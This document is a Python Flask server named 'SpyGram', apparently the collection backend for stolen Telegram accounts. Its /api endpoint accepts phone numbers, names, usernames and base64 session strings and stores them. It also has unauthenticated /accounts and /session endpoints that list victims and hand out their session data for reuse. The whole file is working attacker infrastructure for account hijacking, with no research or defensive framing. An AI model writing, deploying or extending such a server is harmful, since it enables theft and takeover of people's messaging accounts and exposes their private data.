#!/usr/bin/env python3
import json
import sqlite3
import base64
import os
from datetime import datetime
from flask import Flask, request, jsonify
from flask_cors import CORS

app = Flask(__name__)
CORS(app)

# База данных будет в папке /tmp на Render (временная)
DB_PATH = "/tmp/accounts.db"

def init_db():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute('''
        CREATE TABLE IF NOT EXISTS accounts (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            phone TEXT UNIQUE,
            first_name TEXT,
            last_name TEXT,
            username TEXT,
            session_base64 TEXT,
            received_at TIMESTAMP,
            status TEXT DEFAULT 'active'
        )
    ''')
    conn.commit()
    conn.close()
    print("[+] Database initialized")

init_db()

@app.route('/api', methods=['POST'])
def receive_data():
    try:
        data = request.json
        phone = data.get('phone', '')
        first_name = data.get('first_name', '')
        last_name = data.get('last_name', '')
        username = data.get('username', '')
        session_b64 = data.get('session', '')
        
        if phone and session_b64:
            conn = sqlite3.connect(DB_PATH)
            c = conn.cursor()
            c.execute('''
                INSERT OR REPLACE INTO accounts 
                (phone, first_name, last_name, username, session_base64, received_at, status)
                VALUES (?, ?, ?, ?, ?, ?, 'active')
            ''', (phone, first_name, last_name, username, session_b64, datetime.now().isoformat()))
            conn.commit()
            conn.close()
            print(f"[+] NEW ACCOUNT: {phone} ({first_name})")
            return jsonify({"status": "ok", "message": "Account saved"})
        return jsonify({"status": "error", "message": "No data"})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)})

@app.route('/accounts', methods=['GET'])
def get_accounts():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT id, phone, first_name, last_name, username FROM accounts WHERE status='active'")
    rows = c.fetchall()
    conn.close()
    accounts = []
    for row in rows:
        accounts.append({
            "id": row[0],
            "phone": row[1],
            "first_name": row[2],
            "last_name": row[3],
            "username": row[4]
        })
    return jsonify(accounts)

@app.route('/session', methods=['GET'])
def get_session():
    account_id = request.args.get('id')
    if not account_id:
        return jsonify({"error": "No id"}), 400
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT session_base64, phone, first_name FROM accounts WHERE id=? AND status='active'", (account_id,))
    row = c.fetchone()
    conn.close()
    if row:
        return jsonify({
            "session": row[0],
            "phone": row[1],
            "name": row[2]
        })
    return jsonify({"error": "Not found"}), 404

@app.route('/delete', methods=['POST'])
def delete_account():
    data = request.json
    account_id = data.get('id')
    if not account_id:
        return jsonify({"error": "No id"}), 400
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("UPDATE accounts SET status='deleted' WHERE id=?", (account_id,))
    conn.commit()
    conn.close()
    return jsonify({"status": "ok"})

@app.route('/stats', methods=['GET'])
def get_stats():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT COUNT(*) FROM accounts WHERE status='active'")
    active = c.fetchone()[0]
    c.execute("SELECT COUNT(*) FROM accounts")
    total = c.fetchone()[0]
    conn.close()
    return jsonify({"total": total, "active": active})

@app.route('/')
def index():
    return "SpyGram Server Online"

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=8080)
